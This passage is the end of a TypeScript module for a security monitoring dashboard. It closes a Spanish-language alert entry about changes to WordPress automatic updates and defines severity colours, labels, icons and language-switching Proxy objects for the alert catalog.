    category: 'Defense Evasion / System Configuration',
    severityLevels: {
      info: 'Estado de actualizaciones automáticas cambiado desde el panel WP'
    },
    maliciousReasons: [
      'Un atacante con acceso al panel desactiva auto-updates para mantener vulnerabilidades explotables',
      'Desactivación no autorizada como parte de una cadena de ataque'
    ],
    triggerConditions: [
      'El administrador cambia el estado de auto-updates desde el panel WP',
      'Se activan o desactivan actualizaciones automáticas de plugins y/o temas'
    ],
    technicalIndicators: [],
    falsePositives: [
      'Administrador legítimo cambiando configuración según política de la organización',
      'Desactivación temporal para pruebas de compatibilidad'
    ],
    investigationSteps: [
      'Verificar que el cambio fue realizado por un administrador legítimo',
      'Confirmar que el nuevo estado es consistente con la política de la organización',
      'Si se desactivaron auto-updates: ev\u0061luar riesgo de componentes sin parchear'
    ],
    mitigations: {
      immediate: [
        'Si el cambio no fue autorizado, restaurar configuración desde el SIEM',
        'Verificar que no se han desactivado actualizaciones de seguridad críticas'
      ],
      preventive: [
        'Establecer política clara de actualizaciones automáticas',
        'Monitorear cambios en la configuración del sistema',
        'Restringir acceso al panel de administración'
      ]
    },
    retentionRecommended: 'Cambios de configuración: 1 año',
    references: [
      { name: 'WordPress Auto Updates', url: 'https://developer.wordpress.org/plugins/wordpress-org/how-your-readme-txt-works/' }
    ]
  }
};

export const SEVERITY_COLORS = {
  critical: 'bg-red-500/10 text-red-700 border-red-200 dark:text-red-400 dark:border-red-800',
  high: 'bg-orange-500/10 text-orange-700 border-orange-200 dark:text-orange-400 dark:border-orange-800',
  medium: 'bg-yellow-500/10 text-yellow-700 border-yellow-200 dark:text-yellow-400 dark:border-yellow-800',
  low: 'bg-blue-500/10 text-blue-700 border-blue-200 dark:text-blue-400 dark:border-blue-800',
  info: 'bg-slate-500/10 text-slate-700 border-slate-200 dark:text-slate-400 dark:border-slate-800'
};

const SEVERITY_LABELS_ES = {
  critical: 'Crítica',
  high: 'Alta',
  medium: 'Media',
  low: 'Baja',
  info: 'Info'
};

const isEnglishSoc = () => (i18n?.language || 'es').startsWith('en');

// Proxy that dispatches reads to the ES or EN catalog based on current
// i18next language. Keeps direct indexing / Object.keys / Object.values /
// Object.entries consumers working without changes.
export const SOC_ALERT_CATALOG: Record<string, SOCAlert> = new Proxy({} as Record<string, SOCAlert>, {
  get(_t, key: string | symbol) {
    const source = isEnglishSoc() ? SOC_ALERT_CATALOG_EN : SOC_ALERT_CATALOG_ES;
    return (source as any)[key];
  },
  has(_t, key: string | symbol) {
    const source = isEnglishSoc() ? SOC_ALERT_CATALOG_EN : SOC_ALERT_CATALOG_ES;
    return key in (source as any);
  },
  ownKeys() {
    const source = isEnglishSoc() ? SOC_ALERT_CATALOG_EN : SOC_ALERT_CATALOG_ES;
    return Reflect.ownKeys(source as any);
  },
  getOwnPropertyDescriptor(_t, key: string | symbol) {
    const source = isEnglishSoc() ? SOC_ALERT_CATALOG_EN : SOC_ALERT_CATALOG_ES;
    return Reflect.getOwnPropertyDescriptor(source as any, key);
  }
});

export const SEVERITY_LABELS: Record<Severity, string> = new Proxy({} as Record<Severity, string>, {
  get(_t, key: string | symbol) {
    const source = isEnglishSoc() ? SEVERITY_LABELS_EN : SEVERITY_LABELS_ES;
    return (source as any)[key];
  },
  ownKeys() {
    const source = isEnglishSoc() ? SEVERITY_LABELS_EN : SEVERITY_LABELS_ES;
    return Reflect.ownKeys(source as any);
  },
  getOwnPropertyDescriptor(_t, key: string | symbol) {
    const source = isEnglishSoc() ? SEVERITY_LABELS_EN : SEVERITY_LABELS_ES;
    return Reflect.getOwnPropertyDescriptor(source as any, key);
  }
});

export const SEVERITY_ICONS = {
  critical: 'AlertTriangle',
  high: 'AlertOctagon', 
  medium: 'AlertCircle',
  low: 'Info',
  info: 'Info'
};